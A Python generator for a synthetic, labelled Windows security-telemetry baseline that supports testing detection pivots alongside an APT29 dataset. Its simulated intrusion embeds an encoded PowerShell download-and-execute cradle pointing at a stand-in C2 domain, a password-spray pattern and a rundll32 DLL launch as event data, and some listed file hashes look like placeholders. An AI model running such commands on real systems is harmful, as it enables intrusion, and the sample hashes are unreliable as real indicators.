"""
Generate a small, deterministic, ECS-native "corporate baseline" corpus.

Why this exists
---------------
The APT29 / ATT&CK Evaluations capture is real adversary telemetry and is the
primary dataset, but it has three gaps that block the product's own pivot
scenarios:

  1. One interactive user (`pbeesly`). "Similar activity by OTHER users" and
     "other users performing similar activity" have nothing to pivot to.
  2. Zero failed logons (no 4625 anywhere in day1). "Suspicious login" needs
     failures to be suspicious about.
  3. A 33-minute total time span, all from RFC1918 addresses. No external
     source IPs, and no room to test a "configurable time window" pivot.

This module fills exactly those gaps and nothing else. It is SYNTHETIC and is
labelled as such on every document (`soc.dataset_kind: "synthetic"`,
`tags: ["synthetic","baseline"]`) so it can never be mistaken for real capture
data, and so it can be excluded with a single filter.

It is anchored to the same domain (`dmevals.local`), the same four hosts, and
the same user (`pbeesly`) as the APT29 capture, and it ends immediately before
the APT29 window. The result is one coherent 7-day timeline: benign baseline
activity, then the real intrusion.

Determinism
-----------
Fixed seed, fixed anchor date, no wall-clock reads. The same inputs always
produce byte-identical documents, so document IDs are stable and reloading is
idempotent.
"""

from __future__ import annotations

import hashlib
import json
import random
import uuid
from datetime import datetime, timedelta, timezone

from transform_apt29 import ECS_VERSION, host_id_for

# The APT29 day1 capture starts 2020-05-02T02:55:26Z. The baseline ends just
# before it so the two datasets form a single continuous timeline.
ANCHOR = datetime(2020, 5, 2, 2, 50, 0, tzinfo=timezone.utc)
BASELINE_DAYS = 7
SEED = 20200502

DOMAIN = "dmevals.local"
NETBIOS = "dmevals"

# host short name -> (ip, role)
HOSTS = {
    "scranton":  ("10.0.1.4",  "workstation"),
    "nashua":    ("10.0.1.5",  "workstation"),
    "newyork":   ("10.0.0.4",  "domain-controller"),
    "utica":     ("10.0.1.6",  "workstation"),
    "accounting": ("10.0.1.20", "workstation"),
    "warehouse": ("10.0.1.21", "workstation"),
    "reception": ("10.0.1.22", "workstation"),
    "annex":     ("10.0.1.23", "file-server"),
}

# user -> (primary host, is_admin, full name)
USERS = {
    "pbeesly":      ("scranton",   False, "Pam Beesly"),
    "mscott":       ("nashua",     False, "Michael Scott"),
    "dschrute":     ("scranton",   False, "Dwight Schrute"),
    "jhalpert":     ("nashua",     False, "Jim Halpert"),
    "ahernandez":   ("accounting", False, "Angela Hernandez"),
    "kmalone":      ("accounting", False, "Kevin Malone"),
    "obmartinez":   ("warehouse",  False, "Oscar Martinez"),
    "tflenderson":  ("reception",  False, "Toby Flenderson"),
    "cbratton":     ("utica",      False, "Creed Bratton"),
    "rhoward":      ("warehouse",  False, "Ryan Howard"),
    "smithy":       ("utica",      True,  "Stanley Hudson"),
    "svc_backup":   ("annex",      True,  "Backup Service Account"),
}

BENIGN_TREE = [
    (r"C:\Windows\explorer.exe", "explorer.exe", [
        (r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE", "OUTLOOK.EXE",
         r'"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"'),
        (r"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe", "chrome.exe",
         r'"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe"'),
        (r"C:\Windows\System32\cmd.exe", "cmd.exe", r'"C:\Windows\System32\cmd.exe"'),
        (r"C:\Windows\System32\notepad.exe", "notepad.exe",
         r'"C:\Windows\System32\notepad.exe" C:\Users\Public\notes.txt'),
    ]),
    (r"C:\Windows\System32\services.exe", "services.exe", [
        (r"C:\Windows\System32\svchost.exe", "svchost.exe",
         r"C:\Windows\System32\svchost.exe -k netsvcs -p"),
        (r"C:\Program Files\Windows Defender\MsMpEng.exe", "MsMpEng.exe",
         r'"C:\Program Files\Windows Defender\MsMpEng.exe"'),
    ]),
]

BENIGN_PS = [
    "Get-ChildItem -Path C:\\Users -Recurse -Filter *.xlsx",
    "Get-Service | Where-Object {$_.Status -eq 'Running'}",
    "Get-EventLog -LogName System -Newest 20",
    "Import-Module ActiveDirectory; Get-ADUser -Filter *",
    "Test-NetConnection -ComputerName annex.dmevals.local -Port 445",
    "Get-Process | Sort-Object CPU -Descending | Select-Object -First 10",
]

ADMIN_PS = [
    "Invoke-Command -ComputerName annex -ScriptBlock {Get-Volume}",
    "Get-WmiObject -Class Win32_LogicalDisk -ComputerName newyork",
    "New-PSSession -ComputerName newyork -Credential $cred",
]

BENIGN_DOMAINS = [
    ("outlook.office365.com", "52.96.44.34"),
    ("clients4.google.com", "142.250.72.196"),
    ("windowsupdate.microsoft.com", "23.45.109.150"),
    ("annex.dmevals.local", "10.0.1.23"),
    ("newyork.dmevals.local", "10.0.0.4"),
    ("crl.microsoft.com", "23.45.109.140"),
]

BENIGN_HASHES = {
    "explorer.exe":  ("9d1c5ef38e6073661c74660b3a71a76e", "4b7fa56a4e85f88b98d11a6e018698ae3fba5e62",
                      "6d7d3d5b7a6d1a5f3d5e0c9a5b4d7e6f8a9c0b1d2e3f4a5b6c7d8e9f0a1b2c3d"),
    "powershell.exe": ("04029e121a0cfa5991749937dd22a1d9", "9f14025af0065b30e0d9a0a3a35e8b0b2b1c5d55",
                       "de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c"),
    "cmd.exe":       ("8a2122e8162dbef04694b9c3e0b6cdee", "8c4d2e35f8e6d7b31d6d0a2d9cbb1a5e0b4a4d2f",
                      "b99d61d874728edc0918ca0eb10eab93d381e7367e377406e65963366c874450"),
    "rundll32.exe":  ("ef3179d498793bf4234f708d3be28633", "3d6c33d10e9a2c4bdb5b0e1b3a4c5d6e7f8a9b0c",
                      "b53f3c0cd32d7f20849850768da6431e5f876b7bfa61db0aa0700b02873393fa"),
}

# The synthetic intrusion. Deliberately distinct from the APT29 tradecraft so
# the two stories never blur together.
ATTACKER_IP = "45.77.65.211"
ATTACKER_C2 = "185.220.101.44"
ATTACKER_C2_DOMAIN = "cdn-telemetry-sync.net"
SPRAY_TARGETS = ["kmalone", "obmartinez", "rhoward", "tflenderson", "cbratton"]
COMPROMISED_USER = "tflenderson"
COMPROMISED_HOST = "reception"

ENCODED_PS = (
    "powershell.exe -NoP -NonI -W Hidden -Enc "
    "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBE"
    "AG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBjAGQAbgAtAHQAZQBsAGUA"
    "bQBlAHQAcgB5AC0AcwB5AG4AYwAuAG4AZQB0AC8AYQAnACkA"
)
DECODED_PS = (
    "IEX (New-Object Net.WebClient).DownloadString('https://cdn-telemetry-sync.net/a')"
)


def _iso(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.") + \
        f"{dt.microsecond // 1000:03d}Z"


def _sid(user: str) -> str:
    """Stable, well-formed-looking domain SID per account."""
    rid = 1100 + (int(hashlib.md5(user.encode()).hexdigest()[:6], 16) % 800)
    return f"S-1-5-21-1830255721-3727074217-2423397540-{rid}"


class BaselineGenerator:
    def __init__(self, include_original: bool = True,
                 time_shift: timedelta | None = None, seed: int = SEED):
        self.include_original = include_original
        self.time_shift = time_shift or timedelta(0)
        self.rng = random.Random(seed)
        self.docs: list[dict] = []

    # -- public -------------------------------------------------------------

    def generate(self):
        """Yield (doc_id, ecs_doc) pairs. Fully deterministic."""
        self.docs = []
        for day in range(BASELINE_DAYS, 0, -1):
            day_start = (ANCHOR - timedelta(days=day)).replace(
                hour=8, minute=0, second=0, microsecond=0)
            self._workday(day_start, is_last_day=(day == 1))
        self._intrusion(ANCHOR - timedelta(hours=20))

        self.docs.sort(key=lambda d: d["@timestamp"])
        for doc in self.docs:
            if self.time_shift:
                doc["soc"]["time_shift_seconds"] = int(self.time_shift.total_seconds())
            canonical = json.dumps(doc, sort_keys=True, separators=(",", ":"),
                                   ensure_ascii=False)
            doc_id = hashlib.sha1(canonical.encode("utf-8")).hexdigest()
            doc["event"]["id"] = doc_id
            if self.include_original:
                doc["event"]["original"] = canonical
            yield doc_id, doc

    # -- scenario builders --------------------------------------------------

    def _workday(self, day_start: datetime, is_last_day: bool):
        for user, (host, is_admin, full_name) in USERS.items():
            jitter = timedelta(minutes=self.rng.randint(0, 95),
                               seconds=self.rng.randint(0, 59))
            logon_at = day_start + jitter

            # A couple of mistyped passwords before a successful logon: normal,
            # and it gives the "failed logon" baseline that makes the spray on
            # the last day stand out as anomalous rather than unprecedented.
            if self.rng.random() < 0.18:
                for i in range(self.rng.randint(1, 2)):
                    self._logon(user, host, logon_at - timedelta(seconds=90 - i * 30),
                                logon_type="2", outcome="failure",
                                source_ip=HOSTS[host][0])

            self._logon(user, host, logon_at, logon_type="2", outcome="success",
                        source_ip=HOSTS[host][0])
            logon_id = self._logon_id(user, logon_at)

            session_pid = self.rng.randint(2000, 9000)
            self._process_burst(user, host, logon_at, logon_id, session_pid,
                                count=self.rng.randint(3, 7))

            # Network logon to the file server -- gives every user a second
            # host to pivot onto.
            if self.rng.random() < 0.7:
                at = logon_at + timedelta(minutes=self.rng.randint(5, 200))
                self._logon(user, "annex", at, logon_type="3", outcome="success",
                            source_ip=HOSTS[host][0], workstation=host)

            # Admins occasionally RDP into the DC.
            if is_admin and self.rng.random() < 0.6:
                at = logon_at + timedelta(minutes=self.rng.randint(30, 300))
                self._logon(user, "newyork", at, logon_type="10", outcome="success",
                            source_ip=HOSTS[host][0], workstation=host)
                self._powershell(user, "newyork", at + timedelta(minutes=2),
                                 self.rng.choice(ADMIN_PS))

            # Routine PowerShell across many users -- the "other users doing
            # similar things" pivot needs breadth, not just volume.
            if self.rng.random() < 0.55:
                at = logon_at + timedelta(minutes=self.rng.randint(10, 320))
                self._powershell(user, host, at, self.rng.choice(BENIGN_PS))

            for _ in range(self.rng.randint(2, 5)):
                at = logon_at + timedelta(minutes=self.rng.randint(1, 400))
                domain, ip = self.rng.choice(BENIGN_DOMAINS)
                self._dns(user, host, at, domain, ip)
                self._network(user, host, at + timedelta(seconds=1), ip,
                              443 if not ip.startswith("10.") else 445)

            self._logoff(user, host, logon_at + timedelta(hours=self.rng.randint(7, 10)),
                         logon_id)

    def _intrusion(self, start: datetime):
        """Password spray from an external IP -> RDP success -> encoded PowerShell -> C2."""
        # 1. spray: repeated failures against several accounts from one IP
        at = start
        for round_no in range(3):
            for user in SPRAY_TARGETS:
                at += timedelta(seconds=self.rng.randint(3, 11))
                self._logon(user, "newyork", at, logon_type="3", outcome="failure",
                            source_ip=ATTACKER_IP, workstation="kali",
                            sub_status="0xC000006A", tag="spray")

        # 2. one account falls over
        at += timedelta(minutes=4)
        self._logon(COMPROMISED_USER, "newyork", at, logon_type="3", outcome="success",
                    source_ip=ATTACKER_IP, workstation="kali", tag="spray")

        # 3. RDP onto the user's workstation
        at += timedelta(minutes=2)
        self._logon(COMPROMISED_USER, COMPROMISED_HOST, at, logon_type="10",
                    outcome="success", source_ip=ATTACKER_IP, workstation="kali",
                    tag="lateral-movement")
        logon_id = self._logon_id(COMPROMISED_USER, at)

        # 4. encoded PowerShell under explorer.exe
        at += timedelta(seconds=40)
        parent_pid, parent_guid = self.rng.randint(3000, 4000), self._new_guid(at)
        self._process(COMPROMISED_USER, COMPROMISED_HOST, at,
                      exe=r"C:\Windows\explorer.exe", name="explorer.exe",
                      cmdline=r"C:\Windows\Explorer.EXE", pid=parent_pid,
                      guid=parent_guid,
                      parent_exe=r"C:\Windows\System32\userinit.exe",
                      parent_name="userinit.exe", parent_pid=parent_pid - 40,
                      parent_guid=self._new_guid(at - timedelta(seconds=5)),
                      logon_id=logon_id, tag="lateral-movement")

        at += timedelta(seconds=12)
        ps_pid, ps_guid = self.rng.randint(5000, 6000), self._new_guid(at)
        self._process(COMPROMISED_USER, COMPROMISED_HOST, at,
                      exe=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                      name="powershell.exe", cmdline=ENCODED_PS, pid=ps_pid, guid=ps_guid,
                      parent_exe=r"C:\Windows\explorer.exe", parent_name="explorer.exe",
                      parent_pid=parent_pid, parent_guid=parent_guid,
                      logon_id=logon_id, tag="execution")

        self._powershell(COMPROMISED_USER, COMPROMISED_HOST, at + timedelta(seconds=1),
                         DECODED_PS, pid=ps_pid, guid=ps_guid, tag="execution")

        # 5. C2
        at += timedelta(seconds=4)
        self._dns(COMPROMISED_USER, COMPROMISED_HOST, at, ATTACKER_C2_DOMAIN,
                  ATTACKER_C2, pid=ps_pid, guid=ps_guid,
                  exe=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                  tag="command-and-control")
        for beacon in range(6):
            self._network(COMPROMISED_USER, COMPROMISED_HOST,
                          at + timedelta(seconds=5 + beacon * 47), ATTACKER_C2, 443,
                          pid=ps_pid, guid=ps_guid,
                          exe=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                          tag="command-and-control")

        # 6. a child process, so the tree has depth
        at += timedelta(seconds=30)
        self._process(COMPROMISED_USER, COMPROMISED_HOST, at,
                      exe=r"C:\Windows\System32\rundll32.exe", name="rundll32.exe",
                      cmdline=r"rundll32.exe C:\Users\Public\upd.dll,Start",
                      pid=self.rng.randint(6000, 7000), guid=self._new_guid(at),
                      parent_exe=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                      parent_name="powershell.exe", parent_pid=ps_pid,
                      parent_guid=ps_guid, logon_id=logon_id, tag="defense-evasion")

        # 7. and the same tradecraft on a second host, for the
        #    "other users performing similar activity" pivot
        at += timedelta(minutes=25)
        self._logon("rhoward", "warehouse", at, logon_type="10", outcome="success",
                    source_ip=ATTACKER_IP, workstation="kali", tag="lateral-movement")
        at += timedelta(seconds=50)
        pid2 = self.rng.randint(5000, 6000)
        self._process("rhoward", "warehouse", at,
                      exe=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                      name="powershell.exe", cmdline=ENCODED_PS, pid=pid2,
                      guid=self._new_guid(at),
                      parent_exe=r"C:\Windows\explorer.exe", parent_name="explorer.exe",
                      parent_pid=pid2 - 900, parent_guid=self._new_guid(at),
                      logon_id=self._logon_id("rhoward", at), tag="execution")
        self._powershell("rhoward", "warehouse", at + timedelta(seconds=1),
                         DECODED_PS, pid=pid2, tag="execution")

    # -- document builders --------------------------------------------------

    def _base(self, user, host, when, *, categories, types, action, code,
              channel, provider, dataset, tag=None):
        fqdn = f"{host}.{DOMAIN}"
        doc = {
            "@timestamp": _iso(when + self.time_shift),
            "ecs": {"version": ECS_VERSION},
            "event": {
                "kind": "event",
                "category": list(categories),
                "type": list(types),
                "action": action,
                "code": str(code),
                "module": "windows",
                "dataset": dataset,
                "provider": provider,
            },
            "host": {
                "name": fqdn,
                "hostname": host,
                "domain": DOMAIN,
                "id": host_id_for(fqdn),
                "ip": HOSTS[host][0],
                "os": {"family": "windows", "platform": "windows",
                       "name": "Windows 10 Enterprise", "type": "windows"},
            },
            "winlog": {"channel": channel, "event_id": str(code),
                       "provider_name": provider, "computer_name": fqdn},
            "soc": {"dataset": "synthetic-baseline", "dataset_kind": "synthetic",
                    "source_file": "generate_baseline.py"},
            "tags": ["synthetic", "baseline"] + ([tag] if tag else []),
            "related": {"hosts": sorted({fqdn, host})},
        }
        if user:
            doc["user"] = {"name": user, "domain": NETBIOS, "id": _sid(user),
                           "full_name": USERS.get(user, (None, None, user))[2]}
            doc["related"]["user"] = [user]
        return doc

    def _logon(self, user, host, when, *, logon_type, outcome, source_ip,
               workstation=None, sub_status=None, tag=None):
        code = 4624 if outcome == "success" else 4625
        doc = self._base(user, host, when,
                         categories=["authentication", "session"] if outcome == "success"
                         else ["authentication"],
                         types=["start"],
                         action="logged-in" if outcome == "success" else "logon-failed",
                         code=code, channel="Security",
                         provider="Microsoft-Windows-Security-Auditing",
                         dataset="windows.security", tag=tag)
        doc["event"]["outcome"] = outcome
        doc["source"] = {"ip": source_ip, "port": self.rng.randint(49152, 65535)}
        if workstation:
            doc["source"]["domain"] = workstation
            doc["related"]["hosts"] = sorted(set(doc["related"]["hosts"]) | {workstation})
        doc["winlog"]["logon"] = {
            "type": {"2": "Interactive", "3": "Network", "10": "RemoteInteractive"}[logon_type],
            "id": self._logon_id(user, when),
        }
        if outcome == "failure":
            doc["winlog"]["logon"]["failure"] = {
                "status": "0xC000006D",
                "sub_status": sub_status or "0xC000006A",
                "reason": "Unknown user name or bad password",
            }
        doc["winlog"]["event_data"] = {
            "LogonProcessName": "NtLmSsp " if logon_type == "3" else "User32 ",
            "AuthenticationPackageName": "NTLM" if logon_type == "3" else "Negotiate",
            "TargetUserName": user,
            "TargetDomainName": NETBIOS.upper(),
        }
        doc["related"]["ip"] = [source_ip]
        self.docs.append(doc)
        return doc

    def _logoff(self, user, host, when, logon_id):
        doc = self._base(user, host, when,
                         categories=["authentication", "session"], types=["end"],
                         action="logged-out", code=4634, channel="Security",
                         provider="Microsoft-Windows-Security-Auditing",
                         dataset="windows.security")
        doc["event"]["outcome"] = "success"
        doc["winlog"]["logon"] = {"type": "Interactive", "id": logon_id}
        self.docs.append(doc)

    def _process(self, user, host, when, *, exe, name, cmdline, pid, guid,
                 parent_exe, parent_name, parent_pid, parent_guid,
                 logon_id=None, tag=None):
        doc = self._base(user, host, when, categories=["process"], types=["start"],
                         action="process-created", code=1,
                         channel="Microsoft-Windows-Sysmon/Operational",
                         provider="Microsoft-Windows-Sysmon",
                         dataset="windows.sysmon_operational", tag=tag)
        doc["process"] = {
            "entity_id": guid, "pid": pid, "name": name, "executable": exe,
            "command_line": cmdline, "working_directory": f"C:\\Users\\{user}\\",
            "start": doc["@timestamp"],
            "parent": {"entity_id": parent_guid, "pid": parent_pid,
                       "name": parent_name, "executable": parent_exe},
        }
        hashes = BENIGN_HASHES.get(name)
        if hashes:
            doc["process"]["hash"] = {"md5": hashes[0], "sha1": hashes[1],
                                      "sha256": hashes[2]}
            doc["related"]["hash"] = sorted(hashes)
        if logon_id:
            doc["winlog"]["logon"] = {"id": logon_id}
        doc["message"] = f"Process Create: {name} ({pid}) by {parent_name} ({parent_pid})"
        self.docs.append(doc)
        return doc

    def _process_burst(self, user, host, logon_at, logon_id, session_pid, count):
        for _ in range(count):
            root_exe, root_name, children = self.rng.choice(BENIGN_TREE)
            child_exe, child_name, child_cmd = self.rng.choice(children)
            at = logon_at + timedelta(minutes=self.rng.randint(1, 420),
                                      seconds=self.rng.randint(0, 59))
            parent_guid = self._new_guid(at)
            child_pid = session_pid + self.rng.randint(1, 900)
            self._process(user, host, at, exe=child_exe, name=child_name,
                          cmdline=child_cmd, pid=child_pid, guid=self._new_guid(at),
                          parent_exe=root_exe, parent_name=root_name,
                          parent_pid=session_pid, parent_guid=parent_guid,
                          logon_id=logon_id)

    def _powershell(self, user, host, when, script, *, pid=None, guid=None, tag=None):
        pid = pid or self.rng.randint(4000, 9000)
        doc = self._base(user, host, when, categories=["process"], types=["info"],
                         action="powershell-script-block-logged", code=4104,
                         channel="Microsoft-Windows-PowerShell/Operational",
                         provider="Microsoft-Windows-PowerShell",
                         dataset="windows.powershell_operational", tag=tag)
        doc["powershell"] = {
            "file": {
                "script_block_text": script,
                "script_block_id": str(uuid.UUID(int=self.rng.getrandbits(128))),
            },
            "engine": {"version": "5.1.18362.628"},
            "sequence": 1,
            "total": 1,
        }
        doc["process"] = {
            "pid": pid,
            "name": "powershell.exe",
            "executable": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        }
        if guid:
            doc["process"]["entity_id"] = guid
        doc["message"] = script
        self.docs.append(doc)
        return doc

    def _dns(self, user, host, when, qname, resolved, *, pid=None, guid=None,
             exe=None, tag=None):
        doc = self._base(user, host, when, categories=["network"],
                         types=["protocol", "info"], action="dns-query", code=22,
                         channel="Microsoft-Windows-Sysmon/Operational",
                         provider="Microsoft-Windows-Sysmon",
                         dataset="windows.sysmon_operational", tag=tag)
        doc["dns"] = {
            "type": "answer",
            "question": {"name": qname, "type": "A"},
            "resolved_ip": [resolved],
            "answers": [{"data": resolved, "type": "A", "name": qname}],
            "response_code": "NOERROR",
        }
        doc["network"] = {"protocol": "dns"}
        doc["process"] = {
            "pid": pid or self.rng.randint(1000, 9000),
            "name": (exe.rsplit("\\", 1)[-1] if exe else "chrome.exe"),
            "executable": exe or r"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe",
        }
        if guid:
            doc["process"]["entity_id"] = guid
        doc["related"]["ip"] = [resolved]
        doc["related"]["hosts"] = sorted(set(doc["related"]["hosts"]) | {qname})
        self.docs.append(doc)

    def _network(self, user, host, when, dest_ip, dest_port, *, pid=None, guid=None,
                 exe=None, tag=None):
        doc = self._base(user, host, when, categories=["network"],
                         types=["connection", "start"], action="network-connection",
                         code=3, channel="Microsoft-Windows-Sysmon/Operational",
                         provider="Microsoft-Windows-Sysmon",
                         dataset="windows.sysmon_operational", tag=tag)
        src_ip = HOSTS[host][0]
        doc["source"] = {"ip": src_ip, "port": self.rng.randint(49152, 65535)}
        doc["destination"] = {"ip": dest_ip, "port": dest_port}
        doc["network"] = {"transport": "tcp", "direction": "egress", "type": "ipv4"}
        doc["process"] = {
            "pid": pid or self.rng.randint(1000, 9000),
            "name": (exe.rsplit("\\", 1)[-1] if exe else "chrome.exe"),
            "executable": exe or r"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe",
        }
        if guid:
            doc["process"]["entity_id"] = guid
        doc["related"]["ip"] = sorted({src_ip, dest_ip})
        self.docs.append(doc)

    # -- helpers ------------------------------------------------------------

    def _new_guid(self, when: datetime) -> str:
        return "{%08x-%04x-5eac-%04x-%012x}" % (
            self.rng.getrandbits(32), self.rng.getrandbits(16),
            self.rng.getrandbits(16), self.rng.getrandbits(48))

    @staticmethod
    def _logon_id(user: str, when: datetime) -> str:
        raw = hashlib.md5(f"{user}:{when.date()}".encode()).hexdigest()[:6]
        return f"0x{raw}"
